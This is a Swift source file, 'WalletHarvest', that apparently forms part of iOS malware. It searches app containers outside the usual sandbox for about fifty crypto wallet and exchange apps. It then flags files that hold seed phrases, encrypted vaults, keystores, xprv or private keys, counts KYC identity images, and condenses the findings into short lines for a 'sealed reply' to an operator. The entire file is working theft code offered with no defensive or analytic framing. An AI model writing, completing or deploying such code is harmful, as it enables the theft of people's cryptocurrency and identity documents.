import Foundation

/// Looks inside wallet and exchange app containers for the files that hold a
/// key, a seed or a KYC document. The Keychain is out of reach, so what is
/// reported here is the encrypted vault, the keystore and the identity photos
/// that were left on disk.
enum WalletHarvest {
    struct Artifact {
        let bundle: String
        let path: String
        let size: Int
        let hint: String
    }

    static let walletNames = [
        "metamask", "trust", "phantom", "coinbase", "binance", "bitflyer",
        "coincheck", "bybit", "okx", "kraken", "bitget", "mexc", "gate",
        "exodus", "imtoken", "tokenpocket", "mathwallet", "safepal",
        "ledger", "trezor", "bluewallet", "electrum", "blockchain",
        "crypto.com", "cryptocom", "bitcoin", "bitbank", "gmo", "linebitmax",
        "sbi", "rakuten", "bitpoint", "zaif", "liquid", "huobi", "kucoin",
        "uniswap", "rainbow", "argent", "zerion", "rabby", "sui", "solflare",
        "backpack", "keplr", "leap", "ronin", "immutable", "enjin",
    ]

    static let secretHints = [
        "vault", "keystore", "mnemonic", "seed", "privatekey", "secretkey",
        "xprv", "wallet", "keyring", "cipher", "kdf", "keychain",
    ]

    static func scan(limit: Int = 40) -> [Artifact] {
        let root = "/private/var/mobile/Containers/Data/Application"
        guard let entries = try? FileManager.default.contentsOfDirectory(
            atPath: root
        ) else { return [] }
        var out: [Artifact] = []
        for entry in entries {
            let base = root + "/" + entry
            guard let bundle = bundleId(base) else { continue }
            let lower = bundle.lowercased()
            guard walletNames.contains(where: { lower.contains($0) }) else {
                continue
            }
            for file in files(base, depth: 0) {
                guard out.count < limit else { return out }
                let size = (try? FileManager.default.attributesOfItem(
                    atPath: file
                ))?[.size] as? Int ?? 0
                guard size > 0, size < 2_000_000 else { continue }
                guard let hint = hint(in: file) else { continue }
                out.append(
                    Artifact(bundle: bundle, path: file, size: size, hint: hint)
                )
            }
        }
        return out
    }

    /// One line per artifact, short enough for a sealed reply.
    static func lines(limit: Int = 12) -> [String] {
        scan(limit: limit).map { art in
            let name = (art.path as NSString).lastPathComponent
            return String(
                "\(art.bundle) \(art.hint) \(name) \(art.size)B".prefix(185)
            )
        }
    }

    static func kycCount() -> Int {
        let root = "/private/var/mobile/Containers/Data/Application"
        guard let entries = try? FileManager.default.contentsOfDirectory(
            atPath: root
        ) else { return 0 }
        var count = 0
        for entry in entries {
            let base = root + "/" + entry
            guard let bundle = bundleId(base) else { continue }
            let lower = bundle.lowercased()
            guard walletNames.contains(where: { lower.contains($0) }) else {
                continue
            }
            for file in files(base, depth: 0) {
                let ext = (file as NSString).pathExtension.lowercased()
                if ["jpg", "jpeg", "png", "heic", "pdf"].contains(ext) {
                    count += 1
                }
                if count >= 999 { return count }
            }
        }
        return count
    }

    // MARK: - container helpers

    private static func bundleId(_ base: String) -> String? {
        let meta = base
            + "/.com.apple.mobile_container_manager.metadata.plist"
        guard let data = try? Data(contentsOf: URL(fileURLWithPath: meta)),
              let plist = try? PropertyListSerialization.propertyList(
                  from: data, options: [], format: nil
              ) as? [String: Any] else { return nil }
        return plist["MCMMetadataIdentifier"] as? String
    }

    private static func files(_ path: String, depth: Int) -> [String] {
        guard depth < 4 else { return [] }
        let fm = FileManager.default
        guard let entries = try? fm.contentsOfDirectory(atPath: path) else {
            return []
        }
        var out: [String] = []
        for name in entries {
            if name.hasPrefix(".") { continue }
            let full = path + "/" + name
            var isDir: ObjCBool = false
            guard fm.fileExists(atPath: full, isDirectory: &isDir) else {
                continue
            }
            if isDir.boolValue {
                out.append(contentsOf: files(full, depth: depth + 1))
            } else {
                out.append(full)
            }
            if out.count >= 600 { break }
        }
        return out
    }

    private static func hint(in path: String) -> String? {
        let name = (path as NSString).lastPathComponent.lowercased()
        if secretHints.contains(where: { name.contains($0) }) {
            return "name"
        }
        let ext = (path as NSString).pathExtension.lowercased()
        guard ["json", "txt", "plist", "db", "sqlite", "key", ""]
            .contains(ext) else { return nil }
        guard let handle = FileHandle(forReadingAtPath: path) else {
            return nil
        }
        defer { try? handle.close() }
        let head = handle.readData(ofLength: 8_192)
        guard let text = String(data: head, encoding: .utf8)?
            .lowercased() else { return nil }
        if text.contains("mnemonic") || text.contains("secretrecoveryphrase")
            || text.contains("seedphrase") {
            return "seed"
        }
        if text.contains("\"cipher\"") || text.contains("\"kdf\"")
            || text.contains("\"crypto\"") {
            return "vault"
        }
        if text.contains("xprv") { return "xprv" }
        if text.contains("privatekey") || text.contains("private_key") {
            return "privkey"
        }
        if text.contains("keystore") { return "keystore" }
        return nil
    }
}
